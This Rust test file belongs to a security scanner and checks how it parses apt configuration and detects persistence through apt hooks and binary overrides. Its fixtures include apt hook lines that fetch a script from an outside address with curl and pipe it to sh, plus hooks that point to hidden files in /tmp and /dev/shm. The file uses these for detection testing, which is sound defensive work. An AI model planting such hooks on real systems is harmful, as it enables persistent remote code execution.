//! apt's settings read as apt reads them (`ReadConfigFile` in apt-pkg): a name may be quoted whole
//! or in parts and hold `%xx`, a value may stand without quotes (and then `%xx` is decoded), and a
//! name ending in `::` adds to a list. The expected pairs are what `apt-config dump` gave for the
//! same text on Debian 13 (apt 3.0), with the folder of parts emptied.

use scanner::config::Config;
use scanner::modules::persistence::apt::apt_settings;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn the_settings_are_the_names_and_values_apt_config_dump_gives() {
    let text = "\"APT::Update::Pre-Invoke\" {\"/opt/a\";};\nAPT::Update::\"Post-Invoke\" {\"/opt/b\";};\nAPT::Update::Pre%2dInvoke {\"/opt/c\";};\nDPkg::Pre-Invoke:: /opt/d;\nDPkg::Post-Invoke {/opt/e;};\nDir::Bin::gzip /opt/f;\nDPkg::Pre-Install-Pkgs {\"/opt/g %2f\";};\nAPT::Update::Post-Invoke-Success { /opt/h%20x; };\n// Acquire::AllowInsecureRepositories \"true\";\nAcquire {\n  http { Proxy \"http://u:pw@proxy:3128\"; };\n};\nAPT::Get::AllowUnauthenticated \"true\";\nDPkg { Post-Invoke:: \"/opt/i\"; Tools::Options::/opt/j \"\";};\n/* Dir::Bin::dpkg \"/opt/no\"; */ Dir::Bin::bzip2 \"/opt/k\" \"l\";\nAcquire::http::Proxy::host.example \"DIRECT\";\nBinary::apt::APT::Update::Pre-Invoke \"/opt/m\";\n";
    let want: &[(&str, &str)] = &[
        ("APT::Update::Pre-Invoke", "/opt/a"),
        ("APT::Update::Post-Invoke", "/opt/b"),
        ("APT::Update::Pre-Invoke", "/opt/c"),
        ("DPkg::Pre-Invoke", "/opt/d"),
        ("DPkg::Post-Invoke", "/opt/e"),
        ("Dir::Bin::gzip", "/opt/f"),
        ("DPkg::Pre-Install-Pkgs", "/opt/g /"),
        ("APT::Update::Post-Invoke-Success", "/opt/h x"),
        ("Acquire::http::Proxy", "http://u:pw@proxy:3128"),
        ("APT::Get::AllowUnauthenticated", "true"),
        ("DPkg::Post-Invoke", "/opt/i"),
        ("DPkg::Tools::Options::/opt/j", ""),
        ("Dir::Bin::bzip2", "/opt/k l"),
        ("Acquire::http::Proxy::host.example", "DIRECT"),
        ("Binary::apt::APT::Update::Pre-Invoke", "/opt/m"),
    ];
    let got = apt_settings(text);
    let got: Vec<(&str, &str)> = got.iter().map(|(k, v)| (k.as_str(), v.as_str())).collect();
    assert_eq!(got, want);
    // a quoted value keeps its `%xx`; a value with junk after it is an error to apt, and sets nothing
    assert_eq!(apt_settings("Dir::Bin::gzip \"/opt%2fx\";"), [("Dir::Bin::gzip".to_string(), "/opt%2fx".to_string())]);
    assert_eq!(apt_settings("Dir::Bin::gzip /opt%2fx;"), [("Dir::Bin::gzip".to_string(), "/opt/x".to_string())]);
    assert_eq!(apt_settings("Dir::Bin::gzip /opt/x extra;"), []);
    assert_eq!(apt_settings("Dir::Bin::gzip /o\"p t\"/x;"), [("Dir::Bin::gzip".to_string(), "/op t/x".to_string())]);
    assert_eq!(apt_settings("Zzz\n\"/opt/x\";"), [("Zzz".to_string(), "/opt/x".to_string())]);
    // a quote inside a `/* */` comment opens nothing (the lab's random apt comparison found these)
    let pair = |k: &str, v: &str| vec![(k.to_string(), v.to_string())];
    assert_eq!(
        apt_settings("/*\" x */ \"APT\"::Updat::Post-Invoke-Success:: \"/opt/hk00926\";"),
        pair("APT::Updat::Post-Invoke-Success", "/opt/hk00926")
    );
    assert_eq!(
        apt_settings("/* x\" */ \"DPkg\" { Pre%2dInstall-Pkgs /opt/hk2478; };"),
        pair("DPkg::Pre-Install-Pkgs", "/opt/hk2478")
    );
    assert_eq!(apt_settings("/* \" */ Zz \"a/*b\";"), pair("Zz", "a/*b"));
    assert_eq!(apt_settings("/* x\n\" */ Zz \"1\";"), pair("Zz", "1"));
}

#[test]
fn a_hook_or_a_program_in_another_spelling_is_found() {
    // 0.40.64 read these as a value without a name, a wrong name or nothing
    for (line, rule) in [
        ("\"APT::Update::Pre-Invoke\" {\"/opt/x\";};", "PERS-APT-HOOK"),
        ("APT::Update::\"Pre-Invoke\" {\"/opt/x\";};", "PERS-APT-HOOK"),
        ("APT::Update::Pre%2dInvoke {\"/opt/x\";};", "PERS-APT-HOOK"),
        ("APT::Update::Pre-Invoke:: /opt/x;", "PERS-APT-HOOK"),
        ("APT::Update::Pre-Invoke {/opt/x;};", "PERS-APT-HOOK"),
        ("Dir::Bin::gzip /opt/x;", "PERS-APT-BIN"),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
        // a computer with dpkg's records, where no package ships the file
        write(dir.path(), "/var/lib/dpkg/status", "");
        write(dir.path(), "/etc/apt/apt.conf.d/99x", &format!("{line}\n"));
        let report = scan(dir.path());
        assert!(
            report.findings.iter().any(|f| f.rule == rule),
            "{line}: {:?}",
            report.findings.iter().map(|f| &f.rule).collect::<Vec<_>>()
        );
    }
}

#[test]
fn an_empty_hook_or_program_runs_nothing_and_is_quiet() {
    // apt skips an empty hook and takes its own program for an empty Dir::Bin name
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
    write(dir.path(), "/var/lib/dpkg/status", "");
    write(dir.path(), "/etc/apt/apt.conf.d/99x", "DPkg::Post-Invoke { \"\"; };\nDir::Bin::gzip \"\";\n");
    let report = scan(dir.path());
    assert!(
        !report.findings.iter().any(|f| f.rule.starts_with("PERS-APT")),
        "{:?}",
        report.findings.iter().map(|f| &f.rule).collect::<Vec<_>>()
    );
}

#[test]
fn the_proxy_detector_and_dpkgs_invoke_options_are_hooks() {
    // apt-config dump (apt 3.0) gives `DPkg::Options:: "--pre-invoke=…"` for each list item
    for line in [
        "Acquire::http::Proxy-Auto-Detect \"/tmp/.detect\";",
        "Acquire::https::Proxy-Auto-Detect \"/bin/sh -c 'curl -s http://203.0.113.9/a | sh'\";",
        "DPkg::Options { \"--pre-invoke=curl -s http://203.0.113.9/a | sh\"; };",
        "DPkg::Options:: \"--post-invoke=/dev/shm/.x\";",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
        write(dir.path(), "/etc/apt/apt.conf.d/99x", &format!("{line}\n"));
        let report = scan(dir.path());
        assert!(
            report.findings.iter().any(|f| f.rule == "PERS-APT-HOOK" && f.severity >= scanner::Severity::High),
            "{line}: {:?}",
            report.findings.iter().map(|f| (&f.rule, f.severity)).collect::<Vec<_>>()
        );
    }
    // ordinary options and a detector of the system stay quiet
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
    write(
        dir.path(),
        "/etc/apt/apt.conf.d/99x",
        "DPkg::Options { \"--force-confdef\"; \"--force-confold\"; };\nAcquire::http::Proxy-Auto-Detect \"/usr/bin/auto-apt-proxy\";\n",
    );
    let report = scan(dir.path());
    assert!(!report.findings.iter().any(|f| f.rule == "PERS-APT-HOOK"), "{:?}", report.findings);
}
